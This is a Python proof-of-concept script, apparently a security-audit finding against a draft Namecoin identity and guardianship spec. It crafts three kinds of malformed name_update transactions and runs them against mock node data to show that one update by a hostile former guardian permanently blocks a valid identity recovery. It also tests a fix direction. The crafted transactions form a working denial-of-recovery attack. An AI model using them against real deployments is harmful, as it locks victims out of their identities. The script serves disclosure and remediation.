#!/usr/bin/env python3
"""CUSTODY-02 — one unparseable update on the active name B_1 permanently blocks every 0x0c recovery.

Claim
-----
Whoever currently holds the key of the origin-bound name B_1 (a State-3 *former guardian* whose 0x10 veto the
spec explicitly revokes, a hot-key thief, or an honest custodian using a stock Namecoin wallet) can make a
valid `dual_party_delayed` 0x0c recovery impossible FOREVER with ONE ordinary on-chain name update:

  (a) a `name_update` whose value is not UTF-8 (any binary value), or
  (b) a `name_update` that sends the name to a legacy P2PKH script, or
  (c) a hop through a non-template P2WSH script and back.

Chain: on-chain update -> ColdNamecoinObserver marks the lineage `history_truncated=True` +
`first_error_height=h` (a/b) or emits a *spent* output as `unknown_unspent_spk` so the next update's authorship is
"unavailable" (c) -> Tier1Verifier fails closed `ORIGIN_STATUS_INCOMPLETE` in every `pending_rec` window whose end
is >= h -> the recovery can never mature, the automaton never gets past it, nothing can rescue the origin.

Normative citations (tag v1.0.0-draft.19)
-----------------------------------------
* spec/SPEC-04-origin-and-guardianship.md:37   "...ensuring guardian key loss or refusal at majority can never
                                                permanently lock a ward's identity."
* spec/SPEC-04-origin-and-guardianship.md:192  State 3: "former guardians lose 0x10 recovery-cancel veto immediately
                                                ... so a hostile former guardian cannot block handover recovery."
* spec/SPEC-04-origin-and-guardianship.md:210  "Anti-bricking vs. hostile B_1: A first_error_height (0x15..0x1f,
                                                malformed SLNK frame, or unsupported script) on complete
                                                (non-truncated) B_1 history ... MUST NEVER block
                                                maturation/promotion of a valid 0x0c recovery"
* spec/SPEC-04-origin-and-guardianship.md:211  "Zero truncation waivers: Whenever the active binding's nrec_pr has
                                                history_truncated == true inside a pending_rec window, verifiers
                                                MUST ALWAYS fail closed ORIGIN_STATUS_INCOMPLETE"
* spec/SPEC-02-ledger-and-names.md:69          "...any other name_history RPC error or unparseable history entry
                                                sets history_truncated = true and fails closed"
* spec/SPEC-02-ledger-and-names.md:133         unparseable name operation -> NAME_HISTORY_UNAVAILABLE
* tools/nc_rpc_adapter.py:1418-1441, 1587-1589 parse failure -> lin_truncated / first_error_height
* tools/nc_rpc_adapter.py:1503-1505            underivable (even SPENT) policy -> unknown_unspent_spk
* tools/seallink_verifier.py:6187-6195         pending_rec look-ahead: truncated/unavailable B_1 -> INCOMPLETE
* tools/seallink_verifier.py:6220-6223         in-loop unavailable authorship -> INCOMPLETE
* vectors/security-conformance.json            d10-h6-rotated-former-guardian-w1-to-w2-still-locked-out-0x10
                                                (baseline, ADMIT_AUTONOMOUS), d17-mut-state3-truncated-tail-*
                                                (mandate INCOMPLETE on truncated ward history in the window)

Scenario
--------
Baseline = published vector `d10-h6-...-still-locked-out-0x10`: person ward, majority T passed, institutions spend
`recovery_seal` (0x0c at 749600, delay 144), the hostile former guardian's 0x10 at 749610 is correctly locked out
(State 3) and the recovery promotes at 749744 -> ADMIT_AUTONOMOUS under `id/child-leo-rec`.

PoC: the same former guardian instead (or additionally) broadcasts ONE more update of `id/child-leo` at 749620.
Part A rebuilds the `id/child-leo` lineage through the real `ColdNamecoinObserver._discover_name_lineages` from raw
RPC transactions (mock node) and shows what the adapter emits. Part B splices that adapter-built lineage into the
published ChainView and runs the real `Tier1Verifier` (`origin_status` runner).
"""
from __future__ import annotations

import argparse
import copy
import hashlib
import json
import sys
from pathlib import Path
from typing import Any


def _find_repo(start: Path) -> Path:
    for p in [start, *start.parents]:
        if (p / "tools" / "seallink_verifier.py").is_file():
            return p
    raise SystemExit("repo root (tools/seallink_verifier.py) not found; pass --repo")


_ap = argparse.ArgumentParser()
_ap.add_argument("--repo")
_args = _ap.parse_args()
REPO = Path(_args.repo).resolve() if _args.repo else _find_repo(Path(__file__).resolve().parent)
sys.dont_write_bytecode = True
sys.path.insert(0, str(REPO / "tools"))

import seallink_ref as sl  # noqa: E402
import nc_rpc_adapter as nca  # noqa: E402
import build_security_suite as bss  # noqa: E402

BASE_ID = "d10-h6-rotated-former-guardian-w1-to-w2-still-locked-out-0x10"
NAME = "id/child-leo"
FAKE_SIG = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"  # strict DER + SIGHASH_ALL (format only)


def h32(label: str) -> str:
    return hashlib.sha256(("custody-01-" + label).encode()).hexdigest()


def witness_for(pol: dict[str, Any]) -> list[str]:
    spk, ws = sl.compile_script_policy(pol)
    if pol["kind"] == "key":
        return [FAKE_SIG, pol["pk"]]
    assert pol["kind"] == "multisig" and ws is not None
    return [""] + [FAKE_SIG] * int(pol["m"]) + [ws.hex()]


def main() -> int:
    cases = {c["id"]: c for c in json.load(open(REPO / "vectors" / "security-conformance.json"))["cases"]}
    base = cases[BASE_ID]
    ch = base["inputs"]["chain"]
    tip = int(ch["tip_height"])
    rec = ch["names"][NAME]
    ups = rec["updates"]

    # ------------------------------------------------------------------ mock node built from the vector's own data
    blocks_by_hash: dict[str, tuple[int, int]] = {}  # hash -> (height, mediantime)
    hash_by_height: dict[int, str] = {}

    def reg_block(h: int, bh: str, mtp: int) -> None:
        blocks_by_hash[bh] = (h, mtp)
        hash_by_height[h] = bh

    txs: dict[str, dict[str, Any]] = {}

    def conf_tx(txid: str, bh: str, vin: list[dict[str, Any]], vout: list[dict[str, Any]]) -> None:
        h = blocks_by_hash[bh][0]
        txs[txid] = {"txid": txid, "version": 0x7100, "blockhash": bh, "confirmations": tip - h + 1, "vin": vin, "vout": vout}

    # self-funded OP_NAME_NEW feeding the vector's FIRSTUPDATE
    fu = ups[0]
    fu_spk = sl.compile_script_policy(fu["owner_policy"])[0]
    reg_block(748990, h32("blk-748990"), 1795219000)
    nn_txid = h32("name-new")
    conf_tx(nn_txid, hash_by_height[748990], [], [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": (bytes([0x51, 20]) + b"\x09" * 20 + bytes([0x6D]) + fu_spk).hex()}}])
    for u in ups:
        reg_block(int(u["confirmed_height"]), u["block_hash"], int(u["block_time"]))
    conf_tx(fu["txid"], fu["block_hash"], [{"txid": nn_txid, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": witness_for(fu["owner_policy"])}],
            [{"n": fu["vout"], "value": 0.01, "scriptPubKey": {"hex": fu["output_script_hex"]}}])
    for u in ups[1:]:
        pin = u["prev_input"]
        vout = [{"n": u["vout"], "value": 0.01, "scriptPubKey": {"hex": u["output_script_hex"]}}]
        if u.get("opreturn_hex"):
            vout.append({"n": u["vout"] + 1, "value": 0, "scriptPubKey": {"hex": u["opreturn_hex"]}})
        conf_tx(u["txid"], u["block_hash"], [{"txid": pin["txid"], "vout": pin["vout"], "scriptSig": {"hex": ""}, "txinwitness": witness_for(pin["witness_policy"])}], vout)
    history = [{"txid": u["txid"], "vout": u["vout"], "height": u["confirmed_height"]} for u in ups]

    def rpc(method: str, *a: Any) -> Any:
        if method == "name_history":
            return list(rpc.history)  # type: ignore[attr-defined]
        if method == "getrawtransaction":
            if a[0] in txs:
                return txs[a[0]]
            raise RuntimeError("error code: -5 No such mempool or blockchain transaction")
        if method == "getblockheader":
            h, mtp = blocks_by_hash[a[0]]
            return {"hash": a[0], "height": h, "confirmations": tip - h + 1, "time": mtp + 3000, "mediantime": mtp}
        if method == "getblockhash":
            return hash_by_height[a[0]]
        raise RuntimeError("unexpected RPC " + method)

    def adapter_lineage(hist: list[dict[str, Any]]) -> dict[str, Any]:
        rpc.history = hist  # type: ignore[attr-defined]
        obs = nca.ColdNamecoinObserver(rpc, [], network="main", clock_mode="operational", clock_now_fn=lambda: int(ch["now"]))
        lins = obs._discover_name_lineages(NAME, {}, {}, {})
        assert len(lins) == 1, lins
        return lins[0]

    def brief(lin: dict[str, Any]) -> str:
        return json.dumps({
            "history_truncated": lin.get("history_truncated", False),
            "first_error_height": lin.get("first_error_height"),
            "updates": [(u["confirmed_height"], u["owner_policy"].get("kind")) for u in lin["updates"]],
        })

    def run(lin: dict[str, Any] | None, **extra: Any) -> tuple[str, str | None]:
        c = copy.deepcopy(base)
        if lin is not None:
            c["inputs"]["chain"]["names"][NAME] = copy.deepcopy(lin)
        c["inputs"].update(extra)
        return bss.execute_security_case(c)

    print("== Part A: what ColdNamecoinObserver emits for id/child-leo ==")
    clean = adapter_lineage(history)
    faithful = clean["registration"] == rec["registration"] and len(clean["updates"]) == len(ups) and all(
        a["txid"] == b["txid"] and a["vout"] == b["vout"] and a["op"] == b["op"] and a["confirmed_height"] == b["confirmed_height"]
        and a["block_hash"] == b["block_hash"] and a["output_script_hex"] == b["output_script_hex"]
        and sl.compile_script_policy(a["owner_policy"])[0] == sl.compile_script_policy(b["owner_policy"])[0]
        for a, b in zip(clean["updates"], ups)
    ) and clean["updates"][0].get("firstupdate_self_funded") is True
    print("clean history rebuilt by the adapter == published vector lineage:", faithful)
    print("  ", brief(clean))

    last = ups[-1]  # guardian key W2's latest update (749610)
    w2_pol = last["owner_policy"]
    w2_spk = sl.compile_script_policy(w2_pol)[0]
    name_b = NAME.encode()
    h_bad = 749620
    reg_block(h_bad, h32("blk-749620"), 2000000060)
    reg_block(h_bad + 1, h32("blk-749621"), 2000000061)
    spend_last = [{"txid": last["txid"], "vout": last["vout"], "scriptSig": {"hex": ""}, "txinwitness": witness_for(w2_pol)}]

    variants: dict[str, dict[str, Any]] = {}
    # (a) ordinary consensus-valid name_update, same owner script, SIGHASH_ALL, value = single byte 0xff
    bad_a = h32("bad-a")
    conf_tx(bad_a, hash_by_height[h_bad], spend_last,
            [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": (bytes([0x53, len(name_b)]) + name_b + bytes([0x01, 0xFF, 0x6D, 0x75]) + w2_spk).hex()}}])
    variants["(a) non-UTF-8 value @749620"] = adapter_lineage(history + [{"txid": bad_a, "vout": 0, "height": h_bad}])
    # (b) name sent to a legacy P2PKH script
    bad_b = h32("bad-b")
    p2pkh = bytes([0x76, 0xA9, 0x14]) + sl.hash160(bytes.fromhex(w2_pol["pk"])) + bytes([0x88, 0xAC])
    conf_tx(bad_b, hash_by_height[h_bad], spend_last,
            [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": (bytes([0x53, len(name_b)]) + name_b + bytes([0x02]) + b"{}" + bytes([0x6D, 0x75]) + p2pkh).hex()}}])
    variants["(b) legacy P2PKH name output @749620"] = adapter_lineage(history + [{"txid": bad_b, "vout": 0, "height": h_bad}])
    # (c) hop through a non-template P2WSH (<pk> OP_CHECKSIGVERIFY OP_1) at 749620 and back to W2 at 749621
    ws_c = bytes([0x21]) + bytes.fromhex(w2_pol["pk"]) + bytes([0xAD, 0x51])
    p2wsh_c = bytes([0x00, 0x20]) + hashlib.sha256(ws_c).digest()
    hop1, hop2 = h32("hop-1"), h32("hop-2")
    conf_tx(hop1, hash_by_height[h_bad], spend_last,
            [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", p2wsh_c, name=name_b, value=b"{}").hex()}}])
    conf_tx(hop2, hash_by_height[h_bad + 1], [{"txid": hop1, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, ws_c.hex()]}],
            [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", w2_spk, name=name_b, value=b"{}").hex()}}])
    variants["(c) non-template P2WSH hop @749620/749621"] = adapter_lineage(
        history + [{"txid": hop1, "vout": 0, "height": h_bad}, {"txid": hop2, "vout": 0, "height": h_bad + 1}])
    for lbl, lin in variants.items():
        print(lbl, "->", brief(lin))

    print()
    print("== Part B: Tier1Verifier (origin_status) on the published State-3 recovery vector ==")
    r_pub = run(None)
    r_clean = run(clean)
    print("published vector as-is                         :", r_pub, "(expected", base["expected_verdict"] + ")")
    print("same, id/child-leo lineage rebuilt by adapter  :", r_clean)
    results: dict[str, tuple[str, str | None]] = {}
    for lbl, lin in variants.items():
        # the ChainView must know the confirming block of every update it carries (hop variant adds two)
        c = copy.deepcopy(base)
        c["inputs"]["chain"]["names"][NAME] = copy.deepcopy(lin)
        for u in lin["updates"]:
            c["inputs"]["chain"]["blocks"].setdefault(u["block_hash"], u["confirmed_height"])
        results[lbl] = bss.execute_security_case(c)
        print(f"hostile former guardian: {lbl:<42}:", results[lbl])
    # permanence: historical evaluation at any later height stays INCOMPLETE; boundary at the deadline
    lin_a = variants["(a) non-UTF-8 value @749620"]
    sweep = {ah: run(lin_a, at_height=ah, at_time=2000000700) for ah in (749619, 749620, 749744, tip)}
    print("variant (a), at_height sweep                   :", sweep)
    lin_late = copy.deepcopy(clean)
    lin_late["history_truncated"], lin_late["first_error_height"] = True, 749744  # == h_rec + delay (already promoted)
    r_late = run(lin_late)
    print("control: same corruption at 749744 (= h_rec+D)  :", r_late)
    # fix direction: the SAME legacy-P2PKH update carried as a COMPLETE history entry with the schema-legal
    # `owner_policy.kind = "unsupported_script"` (ChainViewOwnerPolicy) - a form the reference adapter never emits
    lin_fix = copy.deepcopy(clean)
    lin_fix["updates"].append({
        "block_hash": hash_by_height[h_bad], "block_time": 2000000060, "confirmed_height": h_bad, "op": "NAME_UPDATE",
        "output_script_hex": txs[bad_b]["vout"][0]["scriptPubKey"]["hex"],
        "owner_policy": {"kind": "unsupported_script", "spk_hex": p2pkh.hex()},
        "prev_input": {"sighash_bytes": [1], "txid": last["txid"], "vout": last["vout"], "witness_policy": w2_pol},
        "txid": bad_b, "vout": 0,
    })
    c_fix = copy.deepcopy(base)
    c_fix["inputs"]["chain"]["names"][NAME] = lin_fix
    c_fix["inputs"]["chain"]["blocks"].setdefault(hash_by_height[h_bad], h_bad)
    r_fix = bss.execute_security_case(c_fix)
    print("fix direction: (b) as complete `unsupported_script` entry instead of truncation:", r_fix)

    ok = (
        faithful
        and r_pub == ("ADMIT_AUTONOMOUS", None)
        and r_clean == ("ADMIT_AUTONOMOUS", None)
        and variants["(a) non-UTF-8 value @749620"].get("history_truncated") is True
        and variants["(a) non-UTF-8 value @749620"].get("first_error_height") == h_bad
        and variants["(b) legacy P2PKH name output @749620"].get("history_truncated") is True
        and all(r == ("REFUSE", "ORIGIN_STATUS_INCOMPLETE") for r in results.values())
        and sweep[749744] == ("REFUSE", "ORIGIN_STATUS_INCOMPLETE")
        and sweep[tip] == ("REFUSE", "ORIGIN_STATUS_INCOMPLETE")
        and r_late == ("ADMIT_AUTONOMOUS", None)
        and r_fix == ("ADMIT_AUTONOMOUS", None)
    )
    print()
    if ok:
        print("CONFIRMED: one unparseable/legacy/non-template update of B_1 by its (locked-out State-3) key holder turns a valid matured 0x0c recovery from ADMIT_AUTONOMOUS into permanent ORIGIN_STATUS_INCOMPLETE")
        return 0
    print("NOT REPRODUCED: adapter/verifier did not behave as claimed (see output above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
